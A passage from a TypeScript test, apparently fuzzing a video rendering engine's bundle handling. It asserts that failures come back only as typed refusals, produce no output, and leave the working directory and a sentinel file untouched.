				// only the typed refusals may come back, each caused by a typed error or by nothing.
				expect(TYPED_REFUSALS, `round ${round}: ${error.code} ${errorDetail(error)}`).toContain(error.code);
				if (error.cause !== undefined) expect(error.cause instanceof BundleError || error.cause instanceof RenderError || error.cause instanceof TemplateError, `round ${round}: ${errorDetail(error)}`).toBe(true);
				codes.set(error.code, (codes.get(error.code) ?? 0) + 1);
				expect(engine.videos.length + engine.frames.length).toBe(0);
			}
			expect(await readdir(dir)).toEqual([]);
		}
		expect((await readdir(parent)).sort()).toEqual(['sentinel.txt', 'work']);
		expect(codes.get('bundle_rejected') ?? 0).toBeGreaterThan(50);
		expect(succeeded).toBeLessThan(120);
	}, 60_000);
});
